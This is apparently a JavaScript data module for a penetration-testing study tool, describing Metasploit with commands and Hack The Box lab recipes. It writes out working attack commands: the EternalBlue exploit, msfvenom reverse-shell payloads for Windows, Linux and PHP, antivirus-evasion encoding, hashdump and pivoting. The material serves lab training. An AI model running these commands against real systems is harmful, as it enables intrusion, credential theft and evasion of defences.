// NullPath Tool — Metasploit (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'metasploit', name: 'Metasploit', category: ToolCategory.EXPLOITATION, tier: ToolTier.TIER_1,
  platforms: ['Linux', 'Windows', 'macOS'], website: 'https://www.metasploit.com', github: 'https://github.com/rapid7/metasploit-framework',
  attackPhases: [AttackPhase.FOOTHOLD, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'The most widely used exploitation framework — from scanning to post-exploitation.',
    longDescription: 'Metasploit Framework is an open-source exploitation framework with 2000+ exploits, 500+ payloads, and extensive post-exploitation modules. It provides a complete penetration testing workflow from vulnerability scanning to privilege escalation. It\'s both a learning tool and a professional-grade framework.',
    keyCapabilities: [
      '2000+ pre-built exploits', 'Meterpreter advanced payload', 'Post-exploitation modules',
      'Payload generation (msfvenom)', 'Multi-handler for reverse shells', 'Database for session management',
      'Pivoting through compromised hosts', 'Auxiliary scanners and fuzzers',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install metasploit-framework', notes: 'Pre-installed' }], verifyCommand: 'msfconsole -v', requiredPrivileges: 'Root for some exploits and bind handlers' },
  coreConcepts: [
    { name: 'Core Commands', items: [
      { flag: 'search', name: 'Search', description: 'Find modules: search type:exploit name:smb', difficulty: Difficulty.BEGINNER },
      { flag: 'use', name: 'Use Module', description: 'Select a module: use exploit/windows/smb/ms17_010_eternalblue', difficulty: Difficulty.BEGINNER },
      { flag: 'info', name: 'Module Info', description: 'Show module details, requirements, options', difficulty: Difficulty.BEGINNER },
      { flag: 'set / setg', name: 'Set Options', description: 'Set required options: set RHOSTS 10.10.10.x', difficulty: Difficulty.BEGINNER },
      { flag: 'options', name: 'Show Options', description: 'List all required and optional settings', difficulty: Difficulty.BEGINNER },
      { flag: 'run / exploit', name: 'Execute', description: 'Launch the module', difficulty: Difficulty.BEGINNER },
      { flag: 'sessions', name: 'Sessions', description: 'List active sessions: sessions -l', difficulty: Difficulty.BEGINNER },
    ]},
    { name: 'Payload Types', items: [
      { flag: 'reverse_tcp', name: 'Reverse TCP', description: 'Target connects back to you. Most common.', difficulty: Difficulty.BEGINNER },
      { flag: 'bind_tcp', name: 'Bind TCP', description: 'Target opens a port, you connect to it.', difficulty: Difficulty.BEGINNER },
      { flag: 'meterpreter', name: 'Meterpreter', description: 'Advanced payload with file ops, pivoting, keylogging.', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'reverse_https', name: 'Reverse HTTPS', description: 'Encrypted reverse shell. Evades detection.', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'EternalBlue (MS17-010)', command: 'msfconsole -q\nuse exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS 10.10.10.x\nset LHOST tun0\nrun', explanation: 'Classic Windows exploit. Gives SYSTEM shell on unpatched Windows 7/2008.', tips: ['Check if vulnerable first: use auxiliary/scanner/smb/smb_ms17_010'] },
    { title: 'Multi/Handler (Catch Reverse Shell)', command: 'use multi/handler\nset payload windows/x64/meterpreter/reverse_tcp\nset LHOST tun0\nset LPORT 4444\nrun', explanation: 'The standard listener for catching reverse shells from msfvenom payloads.' },
    { title: 'Generate Payload with msfvenom', command: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=4444 -f exe -o shell.exe', explanation: 'Generate a Windows executable that connects back to your handler.' },
  ],
  intermediateUsage: [
    { title: 'Linux Payload (ELF)', command: 'msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=4444 -f elf -o shell.elf', explanation: 'Generate Linux reverse shell binary.' },
    { title: 'Web Payloads (PHP/JSP/WAR)', command: 'msfvenom -p php/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=4444 -f raw -o shell.php', explanation: 'PHP shell for upload vulnerabilities.' },
    { title: 'Post-Exploitation: Hashdump', command: 'meterpreter > hashdump\nmeterpreter > run post/windows/gather/smart_hashdump', explanation: 'Dump local SAM hashes from a Meterpreter session.' },
    { title: 'Pivoting through Meterpreter', command: 'meterpreter > run autoroute -s 10.0.0.0/24\nmsf > use auxiliary/scanner/portscan/tcp\nset RHOSTS 10.0.0.0/24', explanation: 'Route traffic through a compromised host to scan internal networks.' },
  ],
  advancedUsage: [
    { title: 'Msfvenom with Encoders', command: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=443 -e x64/xor_dynamic -i 5 -f exe -o encoded.exe', explanation: 'Encode payload to evade basic AV. -i 5 = 5 iterations.', caveats: ['Modern AV detects encoded payloads. Use custom loaders for real engagements.'] },
  ],
  htbRecipes: [
    { name: 'EternalBlue Quick Win', frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'nmap --script smb-vuln-ms17-010 -p 445 10.10.10.x', description: 'Verify MS17-010 vulnerability' },
      { step: 2, command: 'msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.10.x; set LHOST tun0; run"', description: 'One-liner exploit' },
    ], seenIn: ['HTB Blue', 'HTB Legacy'] },
    { name: 'Upload Shell → Handler', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'msfvenom -p php/reverse_php LHOST=10.10.14.x LPORT=4444 -o shell.php', description: 'Generate PHP shell' },
      { step: 2, command: 'Upload shell.php via web vulnerability', description: 'Upload through file upload, LFI, etc.' },
      { step: 3, command: 'msfconsole -q -x "use multi/handler; set payload php/reverse_php; set LHOST tun0; set LPORT 4444; run"', description: 'Catch the reverse shell' },
    ], seenIn: ['Many HTB web boxes'] },
  ],
  commonMistakes: [
    { mistake: 'Wrong LHOST', why: 'Using eth0 IP instead of tun0 (VPN) IP. Target can\'t connect back.', fix: 'Always use tun0 interface IP for HTB. Check with: ip addr show tun0.' },
    { mistake: 'Payload architecture mismatch', why: 'x86 payload on x64 target or vice versa.', fix: 'Check target arch. Use windows/x64/ for 64-bit, windows/ for 32-bit.' },
    { mistake: 'Not setting up handler before triggering payload', why: 'Shell connects back but nothing is listening. Connection dies.', fix: 'Always start multi/handler BEFORE triggering the payload on the target.' },
  ],
  seeAlso: { tools: ['searchsploit', 'pwntools', 'netcat'], technologies: [], externalLinks: [{ name: 'Metasploit Docs', url: 'https://docs.metasploit.com/' }] },
};
